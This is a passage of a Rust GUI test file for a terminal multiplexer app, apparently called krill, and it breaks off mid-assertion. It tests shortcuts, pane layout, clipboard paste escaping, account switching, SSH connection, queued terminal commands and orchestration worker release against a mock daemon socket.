/// OWE-615 원인 4: 일반 문자 키 판정(Ctrl·Alt·Cmd·Fn 없음, 한 글자).
#[test]
fn plain_char_key_gate_for_key_up() {
    let plain = |k: &str| is_plain_char_key(&gpui::Keystroke::parse(k).unwrap());
    assert!(plain("a"));
    assert!(plain("space"));
    assert!(!plain("ctrl-c"));
    assert!(!plain("cmd-c"));
    assert!(!plain("enter"));
    assert!(!plain("left"));
}

#[gpui::test]
fn history_resume_opens_new_tab_without_replacing_existing_session(cx: &mut TestAppContext) {
    let path = state_path("agent-history");
    let (view, cx) = open(cx, path);
    let original = layout_of(&view, cx).active_tab().focused;
    view.update(cx, |shell, _| {
        shell
            .layout
            .set_session(original, krill_proto::SessionId(4));
    });
    let panel = view.read_with(cx, |shell, _| shell.history.clone());
    panel.update(cx, |_, cx| {
        cx.emit(krill_app_core::agent_history::Open {
            host: krill_app_core::hosts::HostId::Local,
            session: krill_proto::SessionId(99),
        });
    });
    cx.run_until_parked();
    let layout = layout_of(&view, cx);
    assert_eq!(layout.tabs().len(), 2);
    assert_eq!(layout.session(original), Some(krill_proto::SessionId(4)));
    assert_eq!(
        layout.session(layout.active_tab().focused),
        Some(krill_proto::SessionId(99))
    );
}

/// One missed ACK probe stays suspect and quiet; a subsequent ACK restores healthy input.
#[gpui::test]
fn liveness_suspect_pane_recovers_on_ack_without_banner(cx: &mut TestAppContext) {
    use std::os::unix::net::UnixStream;

    use krill_proto::input::{Input, InputAck, InputResult, PROBE};
    use krill_proto::screen::Msg as _;

    let (view, cx) = open(cx, state_path("stalled"));
    let pane = layout_of(&view, cx).active_tab().focused;
    let (ours, mut theirs) = UnixStream::pair().unwrap();
    theirs
        .set_read_timeout(Some(std::time::Duration::from_secs(5)))
        .unwrap();
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let shutdown = ours.try_clone().unwrap();
            s.attach_test(pane, krill_proto::SessionId(3), ours, cx);
            s.live.get_mut(&pane).unwrap().sock = Some(shutdown);
        });
    });
    cx.run_until_parked();
    assert_eq!(cx.update(|_, cx| view.read(cx).stalled_banner()), None);
    cx.simulate_keystrokes("enter");
    cx.run_until_parked();
    std::thread::sleep(PROBE + std::time::Duration::from_millis(200));
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.recover_stalled_panes(Now::get(), cx);
            assert_eq!(s.stalled_banner(), None);
            assert!(
                s.live[&pane].sock.is_some(),
                "first missed probe must preserve the connection"
            );
        });
    });
    // ack가 오면 배너가 사라진다(SIGCONT 뒤 복구).
    let id = loop {
        let (kind, body) = krill_proto::ipc::read_frame(&mut theirs).unwrap().unwrap();
        if kind != Input::KIND {
            continue;
        }
        let input = Input::decode(kind, &body).unwrap();
        // Focus/resize reports share the ID sequence, but ACKing those must
        // not settle the real Enter key journal entry.
        if input.bytes == b"\r" {
            break input.id;
        }
    };
    let ack = InputAck {
        id,
        result: InputResult::Applied,
    };
    let encoded = ack.encode().unwrap();
    let (ack_kind, body) = krill_proto::ipc::read_frame(&mut encoded.as_slice())
        .unwrap()
        .unwrap();
    assert_eq!(ack_kind, InputAck::KIND);
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            assert!(s.on_frame(pane, ack_kind, &body, cx));
            assert_eq!(s.stalled_banner(), None);
        });
    });
}

#[gpui::test]
fn unchanged_focus_does_not_save_and_focus_changes_are_coalesced(cx: &mut TestAppContext) {
    let path = state_path("focus-save");
    let (view, cx) = open(cx, path.clone());
    view.update(cx, |s, cx| {
        let pane = s.layout.active_tab().focused;
        for _ in 0..10 {
            s.change(true, cx, |layout| layout.focus(pane));
        }
        s.flush_layout();
        assert!(
            !path.exists(),
            "unchanged focus must not create a layout file"
        );
        s.change(true, cx, |layout| layout.split(Axis::Horizontal));
        let other = s.layout.active_tab().focused;
        s.change(true, cx, |layout| layout.focus(pane));
        s.change(true, cx, |layout| layout.focus(other));
        s.flush_layout();
        assert_eq!(Layout::load(&path).unwrap(), s.layout);
    });
}

#[gpui::test]
fn resize_burst_waits_for_quiet_and_sends_only_final_grid(cx: &mut TestAppContext) {
    cx.update(gpui_component::init);
    let view = cx.new(|cx| Shell::new(None, cx));
    let pane = view.read_with(cx, |s, _| s.layout.active_tab().focused);
    view.update(cx, |s, _| {
        s.live.insert(pane, Live::new(Task::ready(())));
    });
    for cols in 80..90 {
        view.update(cx, |s, cx| s.schedule_fit(pane, (cols, 24), cx));
        cx.run_until_parked();
        cx.executor().advance_clock(Duration::from_millis(5));
        assert_eq!(view.read_with(cx, |s, _| s.live[&pane].pane.grid()), None);
    }
    cx.executor().advance_clock(Duration::from_millis(75));
    cx.run_until_parked();
    assert_eq!(
        view.read_with(cx, |s, _| s.live[&pane].pane.grid()),
        Some((89, 24))
    );
}

#[gpui::test]
fn daemon_watch_disconnect_releases_assertion_when_sidebar_polling_is_stopped(
    cx: &mut TestAppContext,
) {
    cx.update(gpui_component::init);
    let config_dir = state_path("daemon-watch-power")
        .parent()
        .unwrap()
        .to_path_buf();
    std::fs::create_dir_all(&config_dir).unwrap();
    std::fs::write(config_dir.join("settings.toml"), r#"keep_awake = "agent""#).unwrap();
    cx.update(|cx| krill_app_core::settings::init_at(Some(config_dir), cx));
    cx.run_until_parked();
    let view = cx.new(|cx| Shell::new(None, cx));
    view.update(cx, |s, cx| {
        s.sidebar
            .update(cx, |sidebar, cx| sidebar.set_active(false, cx));
        krill_app_core::alert::sync_snapshot(
            &sidebar::Snapshot {
                sessions: vec![sidebar::Session {
                    id: krill_proto::SessionId(609),
                    status: krill_proto::control::AgentStatus {
                        state: krill_proto::control::AgentState::Working,
                        ..krill_proto::control::AgentStatus::UNKNOWN
                    },
                    worktree: None,
                    cwd: None,
                    account: None,
                }],
                trees: std::collections::BTreeMap::new(),
            },
            cx,
        );
        assert!(krill_app_core::alert::is_preventing_sleep(cx));
        s.set_link(Link::Down, cx);
        assert!(!krill_app_core::alert::is_preventing_sleep(cx));
    });
}

#[gpui::test]
#[cfg(target_os = "macos")]
fn shifted_brackets_cycle_tabs_with_macos_keystrokes(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("shifted-bracket-tabs"));
    cx.simulate_keystrokes("cmd-t cmd-t ctrl-1 cmd-d");
    let panes = layout_of(&view, cx).visible();
    assert_eq!(panes.len(), 2);

    // macOS gpui는 ⇧⌘[ / ⇧⌘]의 Shift를 문자에 반영해 ⌘{ / ⌘}로 전달한다.
    for (key, active) in [
        ("cmd-}", 1),
        ("cmd-}", 2),
        ("cmd-}", 0),
        ("cmd-{", 2),
        ("cmd-{", 1),
        ("cmd-{", 0),
    ] {
        cx.simulate_keystrokes(key);
        assert_eq!(layout_of(&view, cx).active(), active, "{key}");
    }

    // Shift 없는 ⌘[ / ⌘]는 같은 탭 안에서 분할 칸만 전환한다.
    cx.simulate_keystrokes("cmd-]");
    assert_eq!(layout_of(&view, cx).active(), 0);
    assert_eq!(layout_of(&view, cx).active_tab().focused, panes[0]);
    cx.simulate_keystrokes("cmd-[");
    assert_eq!(layout_of(&view, cx).active(), 0);
    assert_eq!(layout_of(&view, cx).active_tab().focused, panes[1]);
}

#[gpui::test]
fn orca_parity_shortcuts_pane_cycle_zoom_clear_select_all_and_tab_numbers(cx: &mut TestAppContext) {
    let path = state_path("orca-shortcuts");
    let (view, cx) = open(cx, path);

    // Split right & down -> 3 panes in tab 0, test cmd-] and cmd-[ pane focus cycling and cmd-shift-enter zoom.
    cx.simulate_keystrokes("cmd-d cmd-shift-d");
    let l = layout_of(&view, cx);
    let visible = l.visible();
    assert_eq!(visible.len(), 3);
    assert_eq!(l.active_tab().focused, visible[2]);

    cx.simulate_keystrokes("cmd-]");
    assert_eq!(layout_of(&view, cx).active_tab().focused, visible[0]);

    cx.simulate_keystrokes("cmd-[");
    assert_eq!(layout_of(&view, cx).active_tab().focused, visible[2]);

    // Zoom focused pane (cmd-shift-enter) and unzoom.
    cx.simulate_keystrokes("cmd-shift-enter");
    assert_eq!(
        cx.update(|_, cx| view.read(cx).layout.zoomed_pane()),
        Some(visible[2])
    );
    cx.simulate_keystrokes("cmd-shift-enter");
    assert_eq!(cx.update(|_, cx| view.read(cx).layout.zoomed_pane()), None);

    // Toggle the right panel via cmd-l. ⇧⌘G is Find Previous only and no longer toggles the panel
    // (the Changes tab was removed on 2026-12-07).
    let before_panel = cx.update(|_, cx| view.read(cx).panel_collapsed);
    cx.simulate_keystrokes("cmd-l");
    assert_eq!(
        cx.update(|_, cx| view.read(cx).panel_collapsed),
        !before_panel
    );
    cx.simulate_keystrokes("cmd-l");
    assert_eq!(
        cx.update(|_, cx| view.read(cx).panel_collapsed),
        before_panel
    );
    cx.simulate_keystrokes("cmd-shift-g");
    assert_eq!(
        cx.update(|_, cx| view.read(cx).panel_collapsed),
        before_panel
    );

    // Create 3 tabs and verify ctrl-2, ctrl-tab, ctrl-shift-tab, ctrl-pagedown, ctrl-pageup switch tabs.
    cx.simulate_keystrokes("cmd-t cmd-t");
    assert_eq!(layout_of(&view, cx).tabs().len(), 3);
    cx.simulate_keystrokes("ctrl-1");
    assert_eq!(layout_of(&view, cx).active(), 0);
    cx.simulate_keystrokes("ctrl-2");
    assert_eq!(layout_of(&view, cx).active(), 1);
    cx.simulate_keystrokes("ctrl-tab");
    assert_eq!(layout_of(&view, cx).active(), 1);
    cx.simulate_keystrokes("ctrl-shift-tab");
    assert_eq!(layout_of(&view, cx).active(), 1);
    cx.simulate_keystrokes("escape");
    cx.simulate_keystrokes("ctrl-pageup");
    assert_eq!(layout_of(&view, cx).active(), 0);
    cx.simulate_keystrokes("ctrl-pagedown");
    assert_eq!(layout_of(&view, cx).active(), 1);
    cx.simulate_keystrokes("ctrl-1");
    assert_eq!(layout_of(&view, cx).active(), 0);

    // Attach live session on tab 0 in kitty report-events mode (kitty = 7).
    // Pressing ctrl-1 (staying on tab 0 so pane0 stays live) must not leak key-down or key-up bytes,
    // followed by SelectAll (cmd-a) and ClearPane (cmd-k) sending only 0x0c.
    let (ours0, mut theirs0) = UnixStream::pair().unwrap();
    theirs0
        .set_read_timeout(Some(std::time::Duration::from_secs(2)))
        .unwrap();
    let pane0 = layout_of(&view, cx).active_tab().focused;
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            use krill_proto::screen::{Op, Revision, Seq, encode_update};
            use krill_proto::term_modes::{Modes, TERM_MODES};

            s.layout.set_session(pane0, krill_proto::SessionId(70));
            s.attach_test(pane0, krill_proto::SessionId(70), ours0, cx);
            let modes = Modes { kitty: 7, flags: 0 };
            let body = postcard::to_stdvec(&modes).unwrap();
            assert!(s.on_frame(pane0, TERM_MODES, &body, cx));
            let frame = &encode_update(Revision(1), Seq(0), vec![Op::Reset { cols: 20, lines: 4 }])
                .unwrap()[0];
            let (k, body) = ipc::read_frame(&mut &frame[..]).unwrap().unwrap();
            assert!(s.on_frame(pane0, k, &body, cx));
        });
    });

    cx.simulate_keystrokes("ctrl-1");
    assert_eq!(layout_of(&view, cx).active(), 0);

    // SelectAll (cmd-a) and ClearPane (cmd-k) on live pane0.
    cx.simulate_keystrokes("cmd-a");
    assert!(cx.update(|_, cx| view.read(cx).live.get(&pane0).unwrap().selection.is_some()));
    cx.simulate_keystrokes("cmd-k");
    theirs0
        .set_read_timeout(Some(std::time::Duration::from_millis(20)))
        .unwrap();
    assert!(krill_proto::ipc::read_frame(&mut theirs0).is_err());

    // Jump to tab 2 via ctrl-9, attach a session, close tab 2 (cmd-shift-w): the session ends, so cmd-shift-t opens a fresh tab.
    cx.simulate_keystrokes("ctrl-3");
    assert_eq!(layout_of(&view, cx).active(), 2);
    let (ours, _theirs) = UnixStream::pair().unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.layout.set_session(pane, krill_proto::SessionId(77));
            s.attach_test(pane, krill_proto::SessionId(77), ours, cx);
        });
    });
    cx.simulate_keystrokes("cmd-shift-w");
    assert_eq!(layout_of(&view, cx).tabs().len(), 2);
    cx.simulate_keystrokes("cmd-shift-t");
    let reopened = layout_of(&view, cx);
    assert_eq!(reopened.tabs().len(), 3);
    assert_ne!(
        reopened.session(reopened.active_tab().focused),
        Some(krill_proto::SessionId(77))
    );
}

#[gpui::test]
fn clipboard_image_and_external_paths_paste_into_focused_pane(cx: &mut TestAppContext) {
    use gpui::{ClipboardEntry, ClipboardString, Image, ImageFormat};
    use krill_proto::input::Input;
    use krill_proto::screen::Msg as _;

    let (view, cx) = open(cx, state_path("clipboard-image"));
    let (ours, mut theirs) = UnixStream::pair().unwrap();
    theirs
        .set_read_timeout(Some(std::time::Duration::from_secs(2)))
        .unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(pane, krill_proto::SessionId(42), ours, cx);
        });
    });
    cx.run_until_parked();

    // 1. Clipboard image paste: saves to $TMPDIR/krill-paste/clipboard-<id>.png (0600) and sends path.
    let png_bytes = vec![0x89, b'P', b'N', b'G', 0x0d, 0x0a, 0x1a, 0x0a];
    let img = Image::from_bytes(ImageFormat::Png, png_bytes.clone());
    let expected_path = security::save_clipboard_image(&img).unwrap();
    assert_eq!(std::fs::read(&expected_path).unwrap(), png_bytes);
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt as _;
        let mode = std::fs::metadata(&expected_path)
            .unwrap()
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(mode, 0o600);
    }

    let item = ClipboardItem::new_image(&img);
    cx.update(|window, cx| {
        view.update(cx, |s, cx| s.paste_clipboard_item(&item, window, cx));
    });
    cx.run_until_parked();
    let (k, b) = krill_proto::ipc::read_frame(&mut theirs).unwrap().unwrap();
    let pasted = String::from_utf8(Input::decode(k, &b).unwrap().bytes).unwrap();
    assert!(
        pasted.contains("krill-paste/clipboard-")
            && std::path::Path::new(pasted.trim_end())
                .extension()
                .is_some_and(|ext| ext.eq_ignore_ascii_case("png")),
        "unexpected pasted path: {pasted}"
    );

    // 2. ExternalPaths clipboard paste: shell-escapes spaces in copied file paths even when String entry is also present.
    let ext_item = ClipboardItem {
        entries: vec![
            ClipboardEntry::String(ClipboardString::new("/tmp/my screenshot 1.png".into())),
            ClipboardEntry::ExternalPaths(ExternalPaths(
                [PathBuf::from("/tmp/my screenshot 1.png")]
                    .into_iter()
                    .collect(),
            )),
        ],
    };
    let payload = security::clipboard_paste_payload(&ext_item).unwrap();
    assert_eq!(payload, b"'/tmp/my screenshot 1.png' ");

    // 3. Dead screenshot temp path + filename String + Image falls back to saving the Image (#28245).
    let dead_screenshot = ClipboardItem {
        entries: vec![
            ClipboardEntry::ExternalPaths(ExternalPaths(
                [PathBuf::from(
                    "/var/folders/dead-screenshot-preview/Screen Shot.png",
                )]
                .into_iter()
                .collect(),
            )),
            ClipboardEntry::String(ClipboardString::new("Screen Shot.png".into())),
            ClipboardEntry::Image(img.clone()),
        ],
    };
    let fallback_payload =
        String::from_utf8(security::clipboard_paste_payload(&dead_screenshot).unwrap()).unwrap();
    assert!(
        fallback_payload.contains("krill-paste/clipboard-")
            && std::path::Path::new(fallback_payload.trim_end())
                .extension()
                .is_some_and(|ext| ext.eq_ignore_ascii_case("png")),
        "expected saved clipboard image path, got: {fallback_payload}"
    );

    // 4. CleanShot X JPEG bytes declared as ImageFormat::Png are saved as .jpg via magic-byte sniffing (#27345, #26739).
    let fake_jpeg = gpui::Image::from_bytes(
        ImageFormat::Png,
        vec![0xff, 0xd8, 0xff, 0xe0, 0x00, 0x10, b'J', b'F', b'I', b'F'],
    );
    let saved_jpg = security::save_clipboard_image(&fake_jpeg).unwrap();
    assert_eq!(
        saved_jpg.extension().and_then(|e| e.to_str()),
        Some("jpg"),
        "JPEG bytes declared as PNG must be saved with .jpg extension"
    );
    std::fs::remove_file(saved_jpg).ok();
}

#[gpui::test]
fn account_switch_updates_state_without_auto_switch_notification(cx: &mut TestAppContext) {
    use krill_proto::input::Input;
    use krill_proto::screen::Msg as _;
    use krill_proto::usage::{AccountsSnapshot, AutoSwitchEvent, AutoSwitchPolicy, ProviderKind};

    let layout_path = state_path("account-switch");
    let state_dir = layout_path.parent().unwrap().to_path_buf();
    let (view, cx) = open(cx, layout_path);
    cx.update(|_, cx| {
        krill_app_core::settings::init_at(Some(state_dir.clone()), cx);
        view.update(cx, |s, cx| {
            s.notice = Some("Existing actionable error".into());
            s.apply_accounts_snapshot(
                AccountsSnapshot {
                    accounts: Vec::new(),
                    auto_switch: AutoSwitchPolicy::default(),
                    switched: vec![AutoSwitchEvent {
                        provider: ProviderKind::Claude,
                        from_id: "claude-host".into(),
                        from_label: "Host (.claude)".into(),
                        to_id: "claude-backup".into(),
                        to_label: "Backup Max".into(),
                        reason_percent: 95,
                    }],
                    statuses: Vec::new(),
                    advanced: krill_proto::usage::AccountPolicyState::default(),
                    connections: Box::default(),
                    details: Box::default(),
                },
                cx,
            );
        });
    });
    let notice = cx.update(|_, cx| view.read(cx).notice.clone()).unwrap();
    assert_eq!(notice, "Existing actionable error");
    assert_eq!(
        view.read_with(cx, |s, _| s.accounts_snapshot.switched.len()),
        1
    );

    // Verify state_dir resolution when paths.socket is under `<state_dir>/run/krilld.sock`
    // and live sync of SSH hosts + connect_ssh_host from Config.
    let host = krill_app_core::ssh_hosts::add_host(
        Some(&state_dir),
        "studio-node",
        "owen@10.0.0.42",
        Some(2222),
        None,
    )
    .unwrap()
    .into_iter()
    .next()
    .unwrap();
    let (ours, mut theirs) = UnixStream::pair().unwrap();
    theirs
        .set_read_timeout(Some(std::time::Duration::from_secs(2)))
        .unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.paths = Some(krill_proto::daemon::Paths {
                socket: state_dir.join("run/krilld.sock"),
                holder: PathBuf::from("/bin/echo"),
                krilld: PathBuf::from("/bin/echo"),
            });
            assert_eq!(s.state_dir(cx).as_deref(), Some(state_dir.as_path()));
            s.attach_test(pane, krill_proto::SessionId(91), ours, cx);
        });
        krill_app_core::settings::notify_external_change(cx);
    });
    cx.run_until_parked();
    assert_eq!(cx.update(|_, cx| view.read(cx).ssh_hosts.len()), 1);

    cx.update(|window, cx| {
        view.update(cx, |s, cx| s.connect_ssh_host(&host, Some(window), cx));
    });
    let (k, b) = krill_proto::ipc::read_frame(&mut theirs).unwrap().unwrap();
    let sent = String::from_utf8(Input::decode(k, &b).unwrap().bytes).unwrap();
    assert_eq!(sent, "ssh -t -p 2222 -- owen@10.0.0.42\n");

    // Verify queue_terminal_command triggers Shell::on_config_changed -> run_terminal_command,
    // and preserves FIFO order when multiple commands are queued in the same update cycle.
    cx.update(|_, cx| {
        krill_app_core::settings::queue_terminal_command("npm install -g @openai/codex", cx);
        krill_app_core::settings::queue_terminal_command("opencode auth login", cx);
    });
    cx.run_until_parked();
    let (k2, b2) = krill_proto::ipc::read_frame(&mut theirs).unwrap().unwrap();
    let sent2 = String::from_utf8(Input::decode(k2, &b2).unwrap().bytes).unwrap();
    assert_eq!(sent2, "npm install -g @openai/codex\n");
    let (k3, b3) = krill_proto::ipc::read_frame(&mut theirs).unwrap().unwrap();
    let sent3 = String::from_utf8(Input::decode(k3, &b3).unwrap().bytes).unwrap();
    assert_eq!(sent3, "opencode auth login\n");

    // When the focused pane is a remote SSH host pane with a remote cwd, run_terminal_command
    // must open a new local login-shell tab with a local default folder instead of typing into the remote pane.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            let p = s.layout.active_tab().focused;
            s.layout
                .set_host(p, krill_app_core::hosts::HostId::Remote("gpu-box".into()));
            s.layout.set_launch(
                p,
                Create {
                    account: None,
                    program: Program::Login,
                    cwd: b"/remote/only/path".to_vec(),
                    cols: 80,
                    rows: 24,
                },
            );
            s.run_terminal_command("brew install gh", Some(window), cx);
        });
    });
    assert_eq!(layout_of(&view, cx).tabs().len(), 2);
    let new_pane = layout_of(&view, cx).active_tab().focused;
    assert!(layout_of(&view, cx).host(new_pane).is_local());
    assert_ne!(
        layout_of(&view, cx)
            .launch(new_pane)
            .map(|c| c.cwd.as_slice()),
        Some(b"/remote/only/path".as_slice())
    );

    // When the focused pane is a local Agent pane with a bound account, run_terminal_command
    // must open a new login-shell tab with account: None while keeping the local cwd.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            let p = s.layout.active_tab().focused;
            s.layout.set_launch(
                p,
                Create {
                    account: Some("claude-work".into()),
                    program: Program::Agent {
                        id: "claude".into(),
                    },
                    cwd: b"/tmp/local-project".to_vec(),
                    cols: 80,
                    rows: 24,
                },
            );
            s.run_terminal_command("krill hook install claude --yes", Some(window), cx);
        });
    });
    assert_eq!(layout_of(&view, cx).tabs().len(), 3);
    let clean_pane = layout_of(&view, cx).active_tab().focused;
    let clean_launch = layout_of(&view, cx).launch(clean_pane).cloned().unwrap();
    assert_eq!(clean_launch.account, None);
    assert_eq!(clean_launch.program, Program::Login);
    assert_eq!(clean_launch.cwd, b"/tmp/local-project".to_vec());

    // When all tabs are closed (even if paths is None), run_terminal_command must still create
    // a tab with a complete Create launch.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.paths = None;
            while !s.layout.tabs().is_empty() {
                s.layout.close_tab(0);
            }
            s.run_terminal_command("echo from-empty", Some(window), cx);
        });
    });
    assert_eq!(layout_of(&view, cx).tabs().len(), 1);
    let recovered_pane = layout_of(&view, cx).active_tab().focused;
    let recovered_launch = layout_of(&view, cx)
        .launch(recovered_pane)
        .cloned()
        .expect("new tab from empty layout should have launch metadata");
    assert_eq!(recovered_launch.account, None);
    assert_eq!(recovered_launch.program, Program::Login);
    assert!(!recovered_launch.cwd.is_empty());
}

#[gpui::test]
fn status_bar_keeps_provider_controls_left_and_session_tools_right(cx: &mut TestAppContext) {
    use krill_proto::usage::{AccountInfo, ProviderKind};
    let (view, cx) = open(cx, state_path("status-split"));
    let (ours, _peer) = UnixStream::pair().unwrap();
    cx.update(|_, cx| {
        view.update(cx, |shell, cx| {
            let pane = shell.layout.active_tab().focused;
            shell.layout.set_session(pane, krill_proto::SessionId(81));
            shell.attach_test(pane, krill_proto::SessionId(81), ours, cx);
            // OWE-652: Claude(사용량 있음)·Codex(계정만)만 둔다. agy·opencode는 계정이
            // 없어 알약이 그려지지 않아야 한다. 전역 계정 버튼은 중복이라 없다.
            let account = |provider, id: &str, active: bool, five: Option<u8>| AccountInfo {
                id: id.to_owned(),
                provider,
                label: id.to_owned(),
                email: None,
                profile_dir: String::new(),
                active,
                host_default: false,
                stale: false,
                usage: krill_proto::usage::Snapshot {
                    five_hour: five.map(|percent| krill_proto::usage::Window {
                        percent,
                        resets_at: None,
                    }),
                    seven_day: None,
                },
            };
            shell.accounts_snapshot = (krill_proto::usage::AccountsSnapshot {
                accounts: vec![
                    account(ProviderKind::Claude, "host", true, Some(7)),
                    account(ProviderKind::Codex, "codex-main", true, None),
                ],
                ..Default::default()
            })
            .into();
        });
    });
    cx.simulate_resize(gpui::size(px(1800.), px(900.)));
    cx.run_until_parked();
    let left = cx.debug_bounds("status-bar-left").unwrap();
    let right = cx.debug_bounds("status-bar-right").unwrap();
    let providers = cx.debug_bounds("status-provider-usage").unwrap();
    assert!(left.right() <= right.left(), "{left:?} {right:?}");
    for selector in [
        "status-provider-pill-claude",
        "status-provider-pill-codex",
        "status-usage-refresh",
    ] {
        let bounds = cx.debug_bounds(selector).unwrap();
        assert!(
            bounds.left() >= left.left() && bounds.right() <= left.right(),
            "{selector}: {bounds:?}"
        );
    }
    // OWE-652: 계정 없는 제공자의 알약과 중복 전역 계정 버튼은 그리지 않는다.
    for selector in [
        "status-provider-pill-agy",
        "status-provider-pill-opencode",
        "status-account-switcher",
    ] {
        assert!(
            cx.debug_bounds(selector).is_none(),
            "{selector} must be hidden"
        );
    }
    for selector in [
        "status-daemon",
        "status-usage",
        "status-orchestration-menu",
        "status-ports-menu",
        "status-ssh-switcher",
        "float-terminal",
        "dashboard-popout",
    ] {
        // 데몬 점·포트·SSH는 비정상이거나 1 이상일 때만 그린다.
        let Some(bounds) = cx.debug_bounds(selector) else {
            assert!(
                matches!(
                    selector,
                    "status-daemon" | "status-ports-menu" | "status-ssh-switcher"
                ),
                "{selector} must render"
            );
            continue;
        };
        assert!(providers.right() <= bounds.left(), "{selector}: {bounds:?}");
        assert!(
            bounds.left() >= right.left() && bounds.right() <= right.right(),
            "{selector}: {bounds:?}"
        );
    }
    // Each provider pill opens its own popup in this window, without creating a settings window.
    for selector in ["status-provider-pill-claude", "status-provider-pill-codex"] {
        let bounds = cx.debug_bounds(selector).unwrap();
        cx.simulate_mouse_down(bounds.center(), MouseButton::Left, Modifiers::default());
        cx.simulate_mouse_up(bounds.center(), MouseButton::Left, Modifiers::default());
        cx.run_until_parked();
        assert_eq!(cx.windows().len(), 1);
        assert!(
            cx.update(|window, cx| !view.read(cx).focus.is_focused(window)),
            "{selector}"
        );
        cx.simulate_keystrokes("escape");
        cx.run_until_parked();
    }
}

/// 오케스트레이션 메뉴의 [Release]는 디스패치를 놓아 주는 데서 끝나지 않고 krilld에 `Close`를 보낸다.
#[gpui::test]
fn orchestration_release_button_closes_worker_session(cx: &mut TestAppContext) {
    use krill_proto::orchestration::OrchestrationStore;
    use krill_proto::screen::Msg as _;
    use std::io::Write as _;
    use std::os::unix::net::UnixListener;

    let layout = state_path("orch-release");
    let dir = layout.parent().unwrap().to_path_buf();
    std::fs::create_dir_all(dir.join("run")).unwrap();
    OrchestrationStore::mutate(&dir, |s| {
        let run = s.create_run("Release", None)?;
        let dispatch = s.start_worker(&run.id, None, "w1", "claude", Some(77), "/tmp", "p")?;
        s.stop_or_release_worker(&dispatch.id, false)
    })
    .unwrap();
    let socket = dir.join("run/krilld.sock");
    let listener = UnixListener::bind(&socket).unwrap();
    let (tx, rx) = std::sync::mpsc::channel();
    let closed_sessions = std::sync::Arc::new(std::sync::atomic::AtomicUsize::new(0));
    // 앱의 다른 연결(사이드바·사용량 등)도 이 소켓에 붙으므로 연결마다 요청을 모아 답한다.
    // R2 검증 해제 흐름용으로 List·Capture·Close에 답하고, Close 뒤 세션은 목록에서 사라진다.
    std::thread::spawn(move || {
        while let Ok((mut s, _)) = listener.accept() {
            let tx = tx.clone();
            let closed_sessions = closed_sessions.clone();
            std::thread::spawn(move || {
                let hello = krill_proto::ipc::ServerHello {
                    proto_min: krill_proto::ipc::PROTO_MIN,
                    proto_max: krill_proto::ipc::PROTO_MAX,
                    features: krill_proto::ipc::FEATURES & !krill_proto::daemon::FEAT_HOLDER_WATCH,
                    build: "test".into(),
                    instance_id: 1,
                };
                if s.write_all(&hello.encode().unwrap()).is_err() {
                    return;
                }
                let Ok(Some((k, b))) = krill_proto::ipc::read_frame(&mut s) else {
                    return;
                };
                if krill_proto::ipc::ClientHello::decode(k, &b).is_err() {
                    return;
                }
                while let Ok(Some((k, b))) = krill_proto::ipc::read_frame(&mut s) {
                    if let Ok(request) = krill_proto::control::Request::decode(k, &b) {
                        // R2 검증 해제 흐름: List·Capture에도 답한다. Close 뒤 세션은 목록에서 사라진다.
                        let reply = match &request {
                            krill_proto::control::Request::Close { .. } => {
                                closed_sessions.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
                                Some(krill_proto::control::Reply::Closed)
                            }
                            krill_proto::control::Request::List => {
                                let gone =
                                    closed_sessions.load(std::sync::atomic::Ordering::SeqCst) > 0;
                                let ids: &[u64] = if gone { &[] } else { &[77] };
                                Some(krill_proto::control::Reply::Sessions(
                                    ids.iter()
                                        .map(|id| krill_proto::control::Info {
                                            session: krill_proto::SessionId(*id),
                                            pid: 1,
                                            status: None,
                                        })
                                        .collect(),
                                ))
                            }
                            krill_proto::control::Request::Capture { .. } => {
                                Some(krill_proto::control::Reply::Captured {
                                    seq: krill_proto::screen::Seq(0),
                                    bytes: b"prior output".to_vec(),
                                })
                            }
                            _ => None,
                        };
                        if let Some(reply) = reply {
                            s.write_all(&reply.encode().unwrap()).ok();
                        }
                        tx.send(request).ok();
                    }
                }
            });
        }
    });

    let (view, cx) = open(cx, layout);
    let (ours, _peer) = UnixStream::pair().unwrap();
    cx.update(|_, cx| {
        view.update(cx, |shell, cx| {
            shell.paths = Some(krill_proto::daemon::Paths {
                socket,
                holder: dir.join("missing-holder"),
                krilld: dir.join("missing-krilld"),
            });
            let pane = shell.layout.active_tab().focused;
            shell.layout.set_session(pane, krill_proto::SessionId(81));
            shell.attach_test(pane, krill_proto::SessionId(81), ours, cx);
        });
    });
    cx.simulate_resize(gpui::size(px(1800.), px(900.)));
    cx.run_until_parked();
    let menu = cx.debug_bounds("status-orchestration-menu").unwrap();
    cx.simulate_click(menu.center(), Modifiers::default());
    cx.run_until_parked();
    let release = cx.debug_bounds("orch-worker-release-0").unwrap();
    cx.simulate_click(release.center(), Modifiers::default());
    cx.run_until_parked();

    // R2: Released 저장은 백그라운드 검증 흐름이 끝난 뒤라 기한 안 완료를 기다린다.
    let release_deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
    let store = loop {
        cx.run_until_parked();
        let store = OrchestrationStore::load(&dir).unwrap();
        if store.dispatches[0].is_released() {
            break store;
        }
        assert!(
            std::time::Instant::now() < release_deadline,
            "release did not complete: {:?}",
            store.dispatches[0].status
        );
        std::thread::sleep(std::time::Duration::from_millis(20));
    };
    // R2: Close 전에 터미널 출력을 아카이빙한다.
    assert_eq!(
        store.dispatches[0].archived_output.as_deref(),
        Some("prior output")
    );
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(5);
    let closed = std::iter::from_fn(|| {
        rx.recv_timeout(deadline.saturating_duration_since(std::time::Instant::now()))
            .ok()
    })
    .find(|r| matches!(r, krill_proto::control::Request::Close { .. }));
    assert!(
        matches!(
            closed,
